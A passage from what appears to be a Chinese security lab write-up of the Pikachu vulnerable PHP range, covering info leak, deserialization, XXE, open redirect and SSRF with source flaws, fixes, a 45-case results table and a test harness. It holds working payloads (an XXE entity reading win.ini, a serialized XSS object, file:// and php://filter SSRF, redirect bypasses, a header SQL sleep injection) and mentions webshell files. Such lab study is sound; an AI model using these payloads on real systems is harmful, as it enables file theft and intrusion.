| leak01 | `GET /vul/infoleak/findabc.php?username=vince&password=123456&submit=Login` | 用真实账号登录（注意必须带 `submit=Login`，否则不进登录分支） | 响应 `Set-Cookie`：`abc[uname]=vince`、`abc[pw]=e10adc3949ba59abbe56e057f20f883e` |

`e10adc3949ba59abbe56e057f20f883e` 就是 `md5('123456')`——**加盐都没有，直接反查彩虹表。**

![leak01 口令 MD5 进 Cookie](/images/pikachu-45/leak01-cookie.png?v=2)

#### 成因

1. **把"验证凭据"下发给客户端**：`abc[pw]` 的存在意味着"这个 Cookie 本身就能证明我是谁"。任何能读到 Cookie 的途径（XSS、恶意插件、共用电脑、中间人）都直接变成账号接管。而且它给了攻击者一个**离线**的验证材料：拿着 MD5 随便爆破，服务器毫无察觉。
2. **MD5 无盐**：`md5('123456')` 在彩虹表里是公开常量。存口令必须用 `password_hash()`（bcrypt/argon2），它自带随机盐和可调成本。
3. **`expose_php=On`**：`X-Powered-By: PHP/5.6.9` 直接告诉攻击者"这是 2015 年的 PHP，去查 CVE"。**版本号是最廉价的情报。**
4. **`display_errors=On`**：SQL 报错会把整条语句回显出来（`sqli` 模块里那些 `mysqli_error` 的输出），盲注甚至能靠报错差异做判断。

#### 修复

```php
// 修复前（findabc.php:34-35）
setcookie('abc[uname]', $_GET['username'], time()+36000);
setcookie('abc[pw]', md5($_GET['password']), time()+36000);
```

```php
// 修复后：Cookie 只放"会话标识"，绝不放凭据；并用安全属性
session_start();
$_SESSION['uname'] = $username;                     // 身份放服务端
setcookie(session_name(), session_id(), [
    'httponly' => true,     // JS 读不到，XSS 偷不走
    'samesite' => 'Lax',    // 挡住跨站携带
    'secure'   => false,    // 生产环境 HTTPS 下置 true
    'path'     => '/',
]);
```

```php
// 修复后：口令存储改为 password_hash（自带盐 + 自适应成本）
$hash = password_hash($_POST['password'], PASSWORD_BCRYPT, ['cost' => 12]);
// 校验：
if (password_verify($input, $row['pw_hash'])) { /* 通过 */ }
// 迁移期兼容旧 MD5：password_needs_rehash() 判断，登录成功后静默升级
```

```ini
; 修复后：php.ini 生产配置
expose_php = Off
display_errors = Off
log_errors = On
error_log = "D:/phpstudy_pro/Extensions/tmp/php_error.log"
```

> 这一节最容易被当成"不算漏洞"。但对攻击者来说，**信息泄露是杠杆**：一个版本号省掉半小时探测，一个 MD5 可能直接换一个账号。

---

### 3.12 PHP 反序列化 · 1 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 可控的 `unserialize()` 会触发对象的魔术方法（`__construct`/`__destruct`/`__wakeup`），可导致 XSS、文件删除、乃至 RCE（POP 链） |
| CWE | CWE-502（不可信数据的反序列化） |
| 严重度 | 高（Pikachu 里演示的是 XSS，真实世界常直接 RCE） |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/unserilization/unser.php:18-22  一个"人畜无害"的类，构造函数里 echo 属性
class S{
    var $test = "pikachu";
    function __construct(){
        echo $this->test;          // ← 属性是攻击者可控的
    }
}

// :26  作者直接把答案写在注释里
//O:1:"S":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}

// :30-33  反序列化入口
if(isset($_POST['o'])){
    $s = $_POST['o'];
    if(!@$unser = unserialize($s)){
        $html.="<p>大兄弟,来点劲爆点儿的!</p>";
    }else{
        $html.="<p>{$unser->test}</p>";     // 属性被原样输出
    }
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| unser01 | `POST /vul/unserilization/unser.php` | `o=O:1:"S":1:{s:4:"test";s:31:"<script>alert('unser')</script>";}` | 浏览器弹窗 `unser`——**反序列化 → 魔术方法 → XSS** 的完整链路 |

（注意 `s:31`：字符串长度必须精确等于内容字节数，写错了对象就构造不出来。这是手写序列化最常见的失败点。）

![unser01 反序列化触发 XSS](/images/pikachu-45/unser01.png?v=2)

#### 成因

- **`unserialize()` 的语义是"按字符串重建对象"**——它不区分"这串字符是不是我自己写的"。攻击者因此可以**自定义对象的属性值**，而对象的方法（这里是 `__construct`，真实场景里常是 `__destruct`/`__wakeup`）会自动执行。
- 本例只是 XSS，危害看起来温和。但反序列化的真正杀伤力在于**POP 链**：如果代码库里存在"`__destruct` 里 `unlink($this->file)`"这类类，攻击者就能构造一条链，把"反序列化"变成"任意文件删除"甚至"任意命令执行"。**能不能 RCE，取决于代码里有没有可用的 gadget，而不取决于入口长得像不像危险。**
- `@` 抑制错误只是让失败变安静，不影响攻击成功时的行为。

#### 修复

```php
// 修复前（unser.php:30）
if(!@$unser = unserialize($s)){ ... }
```

```php
// 修复后：① 首选换掉序列化格式（JSON 不构造对象，天然不触发魔术方法）
$data = json_decode($_POST['o'], true);
if (!is_array($data) || !isset($data['test'])) { exit('数据格式不合法'); }
echo htmlspecialchars($data['test'], ENT_QUOTES, 'UTF-8');

// ② 如果历史包袱必须用 unserialize：禁用所有类 + 校验签名
$raw = base64_decode($_POST['o']);
if (!hash_equals(hash_hmac('sha256', $raw, $SECRET), $_POST['sig'] ?? '')) {
    exit('签名校验失败');                       // 攻击者造不出合法签名
}
$obj = unserialize($raw, ['allowed_classes' => false]);   // 只允许标量/数组，禁掉一切对象
```

> 三条铁律：**不给用户 `unserialize` 的入口；必须给就 `allowed_classes=false`；跨信任边界先做 HMAC 签名。**

---

### 3.13 XXE（XML 外部实体注入）· 1 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 读服务器任意文件、SSRF 内网探测、 Billion Laughs 拒绝服务 |
| CWE | CWE-611（XML 外部实体引用限制不当） |
| 严重度 | 高 |
| 前置 | 无（`LIBXML_NOENT` 是关键开关） |

#### 源码缺陷

```php
// vul/xxe/xxe_1.php:49
$data = @simplexml_load_string($xml,'SimpleXMLElement',LIBXML_NOENT);
//                                                  ↑ 这个参数就是"允许替换实体"
```

`LIBXML_NOENT`（NO ENTity，替换实体）是整件事的开关：**它让解析器去"展开"外部实体**，而地址由攻击者的 XML 决定。

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| xxe01 | `POST /vul/xxe/xxe_1.php` | 见下方 XML | 页面回显 win.ini 内容（`[fonts]`、`for 16-bit app support`） |

```xml
<?xml version="1.0"?>
<!DOCTYPE ANY [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<foo>&xxe;</foo>
```

![xxe01 读服务器文件](/images/pikachu-45/xxe01-file.png?v=2)

#### 成因

- XML 规范里的 **DTD + 外部实体**是一项"合法功能"：`<!ENTITY xxe SYSTEM "file:///...">` 声明一个实体，解析器会去**读取该地址**并把它替换到 `&xxe;` 的位置。这个功能设计于"XML 还很单纯"的年代，默认行为是**信任文档里的声明**。
- `LIBXML_NOENT` 一开，等于对文档说"请展开所有实体"。于是攻击者的 XML 就有了读文件的能力——**这是"数据（XML）驱动了解析器去访问资源"**，与 SSRF 同源。
- 关键认知：**XXE 不是"XML 有 bug"，而是"解析器默认太信任文档"。** 所以修复动作是"关能力"，不是"过滤字符"。

#### 修复

```php
// 修复前（xxe_1.php:49）
$data = @simplexml_load_string($xml,'SimpleXMLElement',LIBXML_NOENT);
```

```php
// 修复后：关掉实体替换 + 禁用外部实体加载（libxml2 >= 2.9 默认已禁用，但要显式写清）
libxml_disable_entity_loader(true);        // PHP < 8 必须显式调用
libxml_use_internal_errors(true);

$dom = new DOMDocument();
$dom->loadXML($xml, LIBXML_NONET | LIBXML_NOERROR | LIBXML_NOWARNING);
//                      ↑ 禁止网络访问；不要传 LIBXML_NOENT

if (!$dom) { exit('XML 解析失败'); }
```

```php
// 修复后：如果只需要少量字段，干脆别用 XML —— 换 JSON
$data = json_decode(file_get_contents('php://input'), true, 512, JSON_THROW_ON_ERROR);
```

> 一句话：**XML 解析器解析"不可信文档"时，必须关掉 DTD 与外部实体。** 传 `LIBXML_NOENT` 等于亲手把文件读取能力交出去。

---

### 3.14 不安全的 URL 重定向 · 1 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 用可信域名的链接把用户送到钓鱼站（`http://trusted.com/redirect?url=http://evil.com`） |
| CWE | CWE-601（URL 重定向到不可信站点） |
| 严重度 | 中（是钓鱼链条里最有效的"可信跳板"） |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/urlredirect/urlredirect.php:23
header("location:{$url}");          // $url 直接来自 $_GET
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| redir01 | `GET /vul/urlredirect/urlredirect.php?url=http://127.0.0.1:8081/landing.html` | 外部地址 | 浏览器 302 跳走，最终 URL 变成 `http://127.0.0.1:8081/landing.html`（我自己的钓鱼落地页） |

![redir01 跳转到攻击者页面](/images/pikachu-45/redir01-open.png?v=2)

#### 成因

- 代码意图大概是"登录后跳回来源页"，但 `$_GET['url']` 是**外部可控的绝对地址**。攻击者只要把 `evil.com` 塞进去，就能发一条**看起来指向官方域名**的链接——收件人看到的是 `trusted.com`，落地的却是钓鱼页。这类链接在钓鱼邮件里的点击率极高，因为它过了"看域名"这一关。
- 危险变体：`//evil.com`（协议相对）、`https:evil.com`、`\/\/evil.com`、`%2f%2fevil.com`——**白名单判断如果只查"是不是以 http(s) 开头"，全都能绕。**

#### 修复

```php
// 修复前（urlredirect.php:23）
header("location:{$url}");
```

```php
// 修复后：① 只允许"相对路径"；② 或用白名单域 + 严格解析后再比较
$url = $_GET['url'] ?? '/';

// 方案 A（最省心）：只接受站内相对路径
if (preg_match('#^(https?:)?//#i', $url) || strpos($url, '\\') !== false) {
    $url = '/';                                   // 任何"看起来像外部地址"的一律拒绝
}
header('Location: ' . $url);

// 方案 B：必须跳外部时，用白名单域
$allowHosts = ['127.0.0.1', 'www.pikachu.com'];
$parts = parse_url($url);
if (isset($parts['host']) && !in_array(strtolower($parts['host']), $allowHosts, true)) {
    $url = '/';
}
```

---

### 3.15 SSRF（服务端请求伪造）· 2 个用例

| 项目 | 内容 |
|---|---|
| 风险 | 让**服务器**替攻击者发请求：探内网、读云元数据（`169.254.169.254`）、读本地文件、打内网漏洞 |
| CWE | CWE-918（服务端请求伪造） |
| 严重度 | 高 |
| 前置 | 无 |

#### 源码缺陷

```php
// vul/ssrf/ssrf_curl.php:30
$CH = curl_init($URL);          // $URL 来自 $_GET

// vul/ssrf/ssrf_fgc.php:26
$str = file_get_contents($filename);   // 同一个问题，换个函数
```

#### 复现

| # | 请求 | 载荷 | 结果 |
|---|---|---|---|
| ssrf01 | `GET /vul/ssrf/ssrf_curl.php?url=file:///C:/Windows/win.ini` | `file://` 伪协议 | 回显 win.ini 内容——**curl 支持 file://，于是 SSRF 直接降级成任意文件读取** |
| ssrf02 | `GET /vul/ssrf/ssrf_fgc.php?file=php://filter/read=convert.base64-encode/resource=ssrf.php` | `php://filter` | 回显 `PD9waHA...`（`<?php` 的 base64）——**读到了自己的源码** |

![ssrf01 curl file:// 读本地文件](/images/pikachu-45/ssrf01-curl.png?v=2)

![ssrf02 php://filter 读源码](/images/pikachu-45/ssrf02-fgc.png?v=2)

#### 成因

- **SSRF 的本质是"服务端的网络位置被借用了"**。攻击者从外网无法访问的 `127.0.0.1:3306`、`10.0.0.0/8`、云厂商的 `169.254.169.254`，服务器都能访问——只要能让服务器"替我发一个请求"。
- `curl`/`file_get_contents` 危险的地方在于它们**支持多种协议**：`file://`（读本地文件）、`php://filter`（读源码）、`dict://`、`gopher://`（可以打 Redis/MySQL 等内网服务）、`http://`（探内网端口）。**协议白名单没做，SSRF 就不只是"访问网页"。**
- 还有一个隐蔽点：`curl` 默认会**跟随跳转**（`CURLOPT_FOLLOWLOCATION`）。即使入口处校验了域名，攻击者用一个 302 就能把请求引到内网去。

#### 修复

```php
// 修复前（ssrf_curl.php:30）
$CH = curl_init($URL);
```

```php
// 修复后：协议白名单 + 域名白名单 + 禁止跳转 + 禁止解析到内网 IP
$url = $_GET['url'] ?? '';

$parts = parse_url($url);
if (!isset($parts['scheme'], $parts['host'])) { exit('非法地址'); }
if (!in_array(strtolower($parts['scheme']), ['http', 'https'], true)) {
    exit('只允许 http/https');                  // 直接掐死 file:// php:// gopher:// dict://
}

$host = strtolower($parts['host']);
$allowHosts = ['127.0.0.1'];                    // 只允许访问"明确列出的"目标
if (!in_array($host, $allowHosts, true)) { exit('目标不在白名单'); }

// 防 DNS 重绑定：解析出来的 IP 也不许落在内网段
$ip = gethostbyname($host);
if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
    exit('禁止访问内网地址');
}

$ch = curl_init($url);
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => false,            // 不跟随 302，防止被引到内网
    CURLOPT_PROTOCOLS      => CURLPROTO_HTTP | CURLPROTO_HTTPS,   // 双保险
    CURLOPT_TIMEOUT        => 3,
]);
$resp = curl_exec($ch);
```

> SSRF 的修复要点是"**先限定协议，再限定目标，最后限定解析结果**"三层，缺一层都能被重绑定或 302 绕过。

---

## 四、结果总表

**45 / 45 全部通过。**"判定依据"一列写的是我实际用来确认成功的证据，不是页面文案。

| # | 模块 | 用例 | 判定依据 | 结果 |
|---|---|---|---|---|
| 1 | 暴力破解 | bf01 纯表单爆破 | 回显 `login success` | ✅ |
| 2 | 暴力破解 | bf02 前端校验绕过 + 无锁定 | 20 次错误后第 21 次成功 | ✅ |
| 3 | 暴力破解 | bf03 验证码可复用 | 同一枚验证码连用 2 次均通过 | ✅ |
| 4 | 暴力破解 | bf04 token 现取现用 | 3 次失败无锁定，第 4 次成功 | ✅ |
| 5 | XSS | xss01 反射型 GET | 弹窗 `127.0.0.1` | ✅ |
| 6 | XSS | xss02 反射型 POST | 弹窗 `post-xss` | ✅ |
| 7 | XSS | xss03 存储型 | 刷新两次仍触发，共 3 次 | ✅ |
| 8 | XSS | xss04 DOM 型 | 弹窗 `dom-xss` | ✅ |
| 9 | XSS | xss05 绕过黑名单 | 弹窗 `xss01`（`onerror` 未被删） | ✅ |
| 10 | XSS | xss06 缺 ENT_QUOTES | 悬停弹窗 `1` | ✅ |
| 11 | XSS | xss07 javascript 伪协议 | 点击弹窗 `xss03` | ✅ |
| 12 | XSS | xss08 变量直出 script | 弹窗 `xss04` | ✅ |
| 13 | XSS | xss09 盲打 | 管理员后台弹窗 `blind-xss` | ✅ |
| 14 | CSRF | csrf01 GET 型 | `member.vince` 四项字段被改 | ✅ |
| 15 | CSRF | csrf02 POST 型 | `member.vince` 四项字段被改 | ✅ |
| 16 | CSRF | csrf03 token（`null==null`） | 无 token 首请求直通，改库成功 | ✅ |
| 17 | SQL 注入 | sqli01 数字型 | 回显 `INJ-root@localhost` | ✅ |
| 18 | SQL 注入 | sqli02 字符型 | 回显 `INJ-root@localhost` | ✅ |
| 19 | SQL 注入 | sqli03 搜索型 | 回显注入结果 + XSS | ✅ |
| 20 | SQL 注入 | sqli04 xx 型 | 回显 `INJ-root@localhost` | ✅ |
| 21 | SQL 注入 | sqli05 注册 insert | 库中新增 `INJ88` 且能登录 | ✅ |
| 22 | SQL 注入 | sqli06 对照组（已 escape） | 被拦，回显"登录失败" | ✅ |
| 23 | SQL 注入 | sqli07 布尔盲注 | 真条件有回显/假条件"不存在" | ✅ |
| 24 | SQL 注入 | sqli08 时间盲注 | 响应 3.95s | ✅ |
| 25 | SQL 注入 | sqli09 头注入 | UA 带 `sleep(3)` → 3.03s | ✅ |
| 26 | SQL 注入 | sqli10 宽字节 | 响应含 `INJ-` | ✅ |
| 27 | SQL 注入 | sqli11 删除注入 | `message` 3 条 → 0 条 | ✅ |
| 28 | RCE | rce01 命令注入 | 回显 `Lu` / `LAPTOP-NHG103A6` | ✅ |
| 29 | RCE | rce02 eval 代码执行 | 回显 `PIKA-EVAL-OK:Lu` | ✅ |
| 30 | 文件包含 | fi01 本地包含 | 读到 win.ini `[fonts]` | ✅ |
| 31 | 文件包含 | fi02 远程包含 | 回显 `REMOTE-INCLUDE-OK` | ✅ |
| 32 | 文件下载 | dl01 路径穿越 | HTTP 200，20 字节 marker | ✅ |
| 33 | 文件下载 | dl02 下载到配置 | 697 字节，含 `DBPW` | ✅ |
| 34 | 文件上传 | up01 客户端校验绕过 | `uploads/shell.php` 回显 `UPLOAD-RCE-OK:Lu` | ✅ |
| 35 | 文件上传 | up02 伪造 MIME | `uploads/s2.php` 回显 `UPLOAD-MIME-BYPASS-OK` | ✅ |
| 36 | 文件上传 | up03 图片马 getshell | 落地 jpg + 包含执行 `IMG-SHELL-OK` | ✅ |
| 37 | 越权 | op1 水平越权 | vince 看到 kobe 的手机/地址/邮箱 | ✅ |
| 38 | 越权 | op2 垂直越权 | level=2 建出 `hacker34` | ✅ |
| 39 | 目录遍历 | dir01 require 穿越 | 读到 win.ini | ✅ |
| 40 | 信息泄露 | leak01 口令 MD5 进 Cookie | Cookie 含 `abc[pw]=e10adc...` | ✅ |
| 41 | 反序列化 | unser01 | 弹窗 `unser` | ✅ |
| 42 | XXE | xxe01 读文件 | 回显 win.ini | ✅ |
| 43 | 重定向 | redir01 开放重定向 | 落地 `127.0.0.1:8081/landing.html` | ✅ |
| 44 | SSRF | ssrf01 `file://` | 回显 win.ini | ✅ |
| 45 | SSRF | ssrf02 `php://filter` | 回显 `PD9waHA` | ✅ |

---

## 五、修复优先级

按"能造成多大后果"排，不按漏洞名字排。**同一个业务里，能拿到服务器的永远排在能拿到别人手机号的前面。**

### P0 · 立即修（可直接控制服务器 / 拿到全部数据）

| 优先级 | 漏洞 | 用例数 | 修复动作 |
|---|---|---|---|
| P0-1 | 远程命令/代码执行 | 2 | 删掉 `eval`；命令执行改参数数组 + `escapeshellarg` + 输入白名单 |
| P0-2 | SQL 注入 | 11 | 全部改预处理绑定；`utf8mb4` 钉死字符集；关报错回显；DB 账号降权 |
| P0-3 | 文件上传 | 3 | 后缀白名单 + 随机名 + 存站点根外 + **目录禁执行** |
| P0-4 | 文件包含（含远程） | 2 | `allow_url_include=Off` + 白名单键值映射 |
| P0-5 | 反序列化 | 1 | 换 JSON；必须用时 `allowed_classes=false` + HMAC 签名 |
| P0-6 | XXE | 1 | 关 `LIBXML_NOENT`、禁外部实体、`LIBXML_NONET` |

**合计 20 个用例。** 这 6 类的共同点：**一条链就能从"未登录"走到"服务器归我"。**

### P1 · 一周内修（可冒充他人 / 拿到账号）

| 优先级 | 漏洞 | 用例数 | 修复动作 |
|---|---|---|---|
| P1-1 | XSS | 9 | 按输出上下文编码（`ENT_QUOTES` / `json_encode`）+ CSP 兜底 |
| P1-2 | CSRF | 3 | 写操作只允许 POST + `hash_equals` 比 token + SameSite + Origin 校验 |
| P1-3 | 越权 | 2 | 身份只从会话取；管理接口统一 `require_admin()` |
| P1-4 | 任意文件下载 | 2 | `basename` + `realpath` 边界 + 文件放站点根外 |
| P1-5 | SSRF | 2 | 协议白名单 + 域名白名单 + 禁跳转 + 禁内网 IP |

**合计 18 个用例。** 这些洞通常需要"受害者做点什么"（点链接、访问页面），但一旦成功就是账号级接管。

### P2 · 一个月内修（暴露面与体验）

| 优先级 | 漏洞 | 用例数 | 修复动作 |
|---|---|---|---|
| P2-1 | 暴力破解 | 4 | 失败计数锁定 + 递增延迟 + 验证码一次性 + IP 限流 |
| P2-2 | 目录遍历 | 1 | 白名单（同 P0-4 的思路） |
| P2-3 | 敏感信息泄露 | 1 | Cookie 不放凭据、`password_hash`、`expose_php=Off`、`display_errors=Off` |
| P2-4 | 开放重定向 | 1 | 只允许相对路径 / 域名白名单 |

**合计 7 个用例。20 + 18 + 7 = 45。**

---

## 六、踩坑清单

这一节是"我实际卡住过的地方"，不是网上一抄一大把的那种。**如果你也在搭这个靶场，按顺序看能省几个小时。**

| # | 坑 | 现象 | 解法 |
|---|---|---|---|
| 1 | 目录名是 `pikachu-master` | 访问 `/pikachu/` 直接 404 | 用 `/pikachu-master/`；或改目录名 / 加 vhost 别名 |
| 2 | phpStudy 面板不拉起服务 | 浏览器"无法访问"，`netstat` 里 80/3306 都没监听 | 命令行手动起 `mysqld.exe` 与 `httpd.exe`（见 1.3） |
| 3 | `httpd -k restart` 无效 | 报 `AH00436: No installed service named "Apache2.4"` | Apache 不是服务安装的；`taskkill /F /IM httpd.exe` 后重启 |
| 4 | `upload_tmp_dir` 未设置 | 三个上传用例全部失败，`$_FILES['error']` = `UPLOAD_ERR_NO_TMP_DIR`（4） | php.ini 里设置 `upload_tmp_dir` 并 `mkdir` 建好目录 |
| 5 | `allow_url_include=Off` | `fi02` 远程包含直接失败，PHP 拒绝包含 URL | php.ini 改 `On`（**仅实验环境**，生产必须 Off） |
| 6 | `pkxss` 库不存在 | 盲打后台打不开/写入失败 | 先访问 `pkxss/pkxss_install.php` 初始化四张表 |
| 7 | 宽字节注入发不出原始字节 | 浏览器里 `%df` 被二次编码成 `%C3%9F`，注入永远不生效 | 用脚本（requests/Burp）发**原始 0xDF 0x27 字节**，别用浏览器地址栏 |
| 8 | 验证码"复用"做不出来 | 每次刷新页面，`$_SESSION['vcode']` 都被重置成新的 | 验证码图片每加载一次就换票；复用必须**取一次票后连续 POST**，不能重载页面 |
| 9 | 表单里 `name="submit"` 遮蔽了 `form.submit()` | `document.forms[0].submit()` 报"不是函数"/ 静默失败 | 用 `HTMLFormElement.prototype.submit.call(form)`，并手动补一个隐藏的 `submit` 字段 |
| 10 | `clientcheck.php` 的前端 `checkFileExt()` 遇到非法后缀会 `location.reload(true)` | 在同一次页面操作里改文件后上下文被销毁，后续 `set_input_files` 全报错 | 上传类用例别在浏览器里点，用 `requests` 直接发 multipart；顺手也就绕过了 JS |
| 11 | CSRF 三个登录页是 GET | 用 POST 登录永远失败 | `csrf_get_login.php` / `csrf_post_login.php` / `token_get_login.php` 都是 `method="get"` + `$_GET['submit']` |
| 12 | HTTP 头注入用 `and` 不生效 | `sleep(3)` 不延迟，看起来"注入失败" | 头里的 payload 用 `or`：`' or (select sleep(3)) or '1'='1`；`'' and sleep(3)` 因短路不执行 |
| 13 | 下载接口截图是空白 | 接口直接吐文件流，浏览器触发下载，页面留白 | 截图改为渲染响应正文（内容原文即证据） |
| 14 | 控制台中文乱码 | Python 输出中文变问号/乱码 | 跑脚本前 `set PYTHONIOENCODING=utf-8`（Windows） |

---

## 七、附录

### 附录 A：这套用例是怎么跑起来的

45 个用例不是手工点出来的——手工点没法保证"每次都一样"，也没法留证据。我写了一个自动化 harness，每轮从干净状态跑一遍全量：

```
pikachu-lab/
├── harness.py          # 45 个用例 + 截图 + 断言（1032 行）
├── reset.py            # 跑测前把靶场复位到出厂基线
├── attacker/           # 攻击者站点（8081 端口）
│   ├── csrf_get.html       # GET 型 CSRF（<img>）
│   ├── csrf_post.html      # POST 型 CSRF（自动提交表单）
│   ├── shell.txt           # 远程包含用载荷
│   ├── shell.php           # up01 用 webshell
│   ├── s2.php              # up02 用 MIME 绕过载荷
│   ├── img_shell.jpg       # up03 图片马（真实 JPEG + 尾部 PHP）
│   └── landing.html        # 重定向/钓鱼落地页
└── evidence/
    ├── shots/          # 45 张截图
    ├── raw/            # 原始响应 HTML（留档复核）
    └── results.json    # 每个用例的结构化结果
```

技术栈：Python 3.13 + Playwright（Edge headless）+ requests + 直接调 `mysql.exe` 做断言。

**跑一轮全量：**

```bash
cd pikachu-lab
python reset.py            # 复位：member 7 行 / users 3 行 / message 3 条 / 清上传目录
python harness.py all      # 45 个用例，逐条打印 PASS/FAIL
```

`harness.py` 里的四个关键设计（也是踩坑换来的）：

| 设计 | 解决什么问题 |
|---|---|
| `post()` 用 `HTMLFormElement.prototype.submit.call(f)` + 手工补 `submit` 字段 | 绕过页面自有 JS 校验，同时保证 PHP 侧 `isset($_POST['submit'])` 为真 |
| `post_current()` 不重新导航，只在当前文档提交 | 验证码/token 这类"每次 GET 都会换票"的页面，必须先取票再投票 |
| 每个用例独立 `browser.new_context()` | 会话互不污染（比如 `op2` 要用 level=2 账号，不能带着 admin 的 Cookie） |
| 断言优先查 MySQL / 访问落地文件，而不是查页面文本 | 页面说"成功"不算数；**库里的行、磁盘上的文件才算数** |

### 附录 B：证据是怎么采的，为什么可信

这部分我想写清楚，因为"截图能证明什么"其实是件很容易糊弄的事。

1. **截图来自真实浏览器渲染。** Playwright 驱动 Edge，每个用例独立上下文，截图前滚到页面顶部、`full_page=True` 抓整页。
2. **XSS 弹窗是怎么进截图的。** 原生 `alert()` 属于浏览器 UI，`page.screenshot()` 抓不到。脚本用 `page.on("dialog")` 捕获**浏览器真实抛出的弹窗文本**，截图时在页面内还原一个同尺寸、同样式的对话框（`127.0.0.1:80 显示` + 真实文本 + "确定"按钮）。**弹窗文本来自浏览器事件，页面业务内容一个字节都没改，截图里也没有额外压任何横幅或请求行。** 下载类接口（`dl01`/`dl02`）浏览器会直接触发下载、页面留白，这两张改成把接口响应正文渲染出来，正文就是服务器真实返回的原始字节。
3. **每个结论都有第二、第三处独立证据。** 举三个例子：
   - `csrf01`：不只截页面，还跑了 `select sex,phonenum,address,email from member where username='vince'` —— 改前改后两行输出就是铁证。
   - `up03`：不只看"上传成功"提示，还去 `uploads/2026/11/26/` 找到文件，再用 `fi_local.php` 包含它拿到 `IMG-SHELL-OK` —— **能执行才算 getshell**。
   - `sqli11`：不信页面提示，直接 `select count(*) from message`，3 → 0。
4. **可重复。** 每轮先 `reset.py` 复位（member 7 行、users 3 行、message 3 条、清空上传目录与盲打库），再跑全量，45/45 稳定复现。你拿到这套脚本，在自己机器上改两个常量（站点路径、MySQL 路径）就能原样重跑。

### 附录 C：与公开参考文章的差异（为什么我写的和别人的不一样）

写之前我参考了网上流传的一份 Pikachu 通关记录，结构上受益很多，但**结论部分我以自己机器的实测为准**，有三处明确不同：

| 主题 | 常见说法 | 我的实测结论 | 差异原因 |
|---|---|---|---|
| CSRF Token | "有 token 就防住了" | **`null == null` 会让首次请求直接通过**。会话里还没生成 token 时，`$_GET['token']` 和 `$_SESSION['token']` 都是 `null`，`==` 判断为真 | 那一步用的是宽松比较；必须 `hash_equals()` 严格比较才安全。这是 PHP 类型比较的经典陷阱，值得单独拎出来说 |
| 验证码复用 | "用 Burp 重放请求即可" | 光重放不够：**验证码图片每加载一次就会重置 `$_SESSION['vcode']`**。必须先取一次票，然后在**同一个会话里连续 POST**，不能重载页面 | 页面顶部那张验证码图是 `<img src="/inc/showvcode.php">`，每次渲染都生成新票 |
| 删除注入 | "`is_numeric` 挡住了，要靠别的姿势" | 源码里 `is_numeric` 那行**是被注释掉的**（`sqli_del.php:36` 附近），直接 `id=1 or 1=1` 就能删全表 | 不同版本/不同人的靶场包内容有差异，必须看自己机器上的源码，不能照抄结论 |

另外环境也不同（参考文章用的是 PHP 7.3.4、路径 `/pikachu/`、口令 `pikachu:123456`；我这台是 PHP 5.6.9、`/pikachu-master/`、`root:root`）。**凡涉及"具体行号""具体报错""具体行为"的结论，都应该在自己的环境里重新核一遍**——这也是我坚持每条都指到 `文件:行号` 的原因。

### 附录 D：一句话总结 15 类漏洞的成因

打完之后回看，45 个用例其实只有 **6 类根因**。把这 6 条记住，比记 45 个 payload 有用得多：

| 根因 | 涉及模块 | 一句话 |
|---|---|---|
| ① 数据与代码没分离 | SQL 注入、RCE、XXE、反序列化 | 用户输入进了"代码层"（SQL/命令/PHP/XML/序列化），解析器分不清它是数据还是指令 |
| ② 输出没按上下文编码 | XSS（9 个） | 数据进了 HTML/JS 解析器，没做对应的编码或转义 |
| ③ 路径由用户决定 | 文件包含、下载、上传、目录遍历 | `include`/`fopen`/`move_uploaded_file` 的目标路径可控 |
| ④ 只认证不授权 | 越权、CSRF | 验了"登录了没"，没验"该不该做""是不是本人意愿" |
| ⑤ 防护落在错误的位置 | 暴力破解、文件上传（前端校验） | 校验放在客户端 / 放在攻击者能绕过的一侧 |
| ⑥ 默认配置不安全 | 信息泄露、SSRF、反序列化 | `display_errors=On`、`allow_url_include=On`、`curl` 支持全协议、`LIBXML_NOENT` |

**最后一句话**：靶场里的每一关都是"一个函数用错了"，真实系统里的漏洞是"几十个函数都用错了"——所以真正要练的不是 payload，而是**看到 `$_GET` 就条件反射地问一句："它最后进了哪个函数？"**

---

*本文所有测试均在本机隔离环境（`127.0.0.1`）完成，数据为靶场自带/自建测试数据，未涉及任何真实系统。*
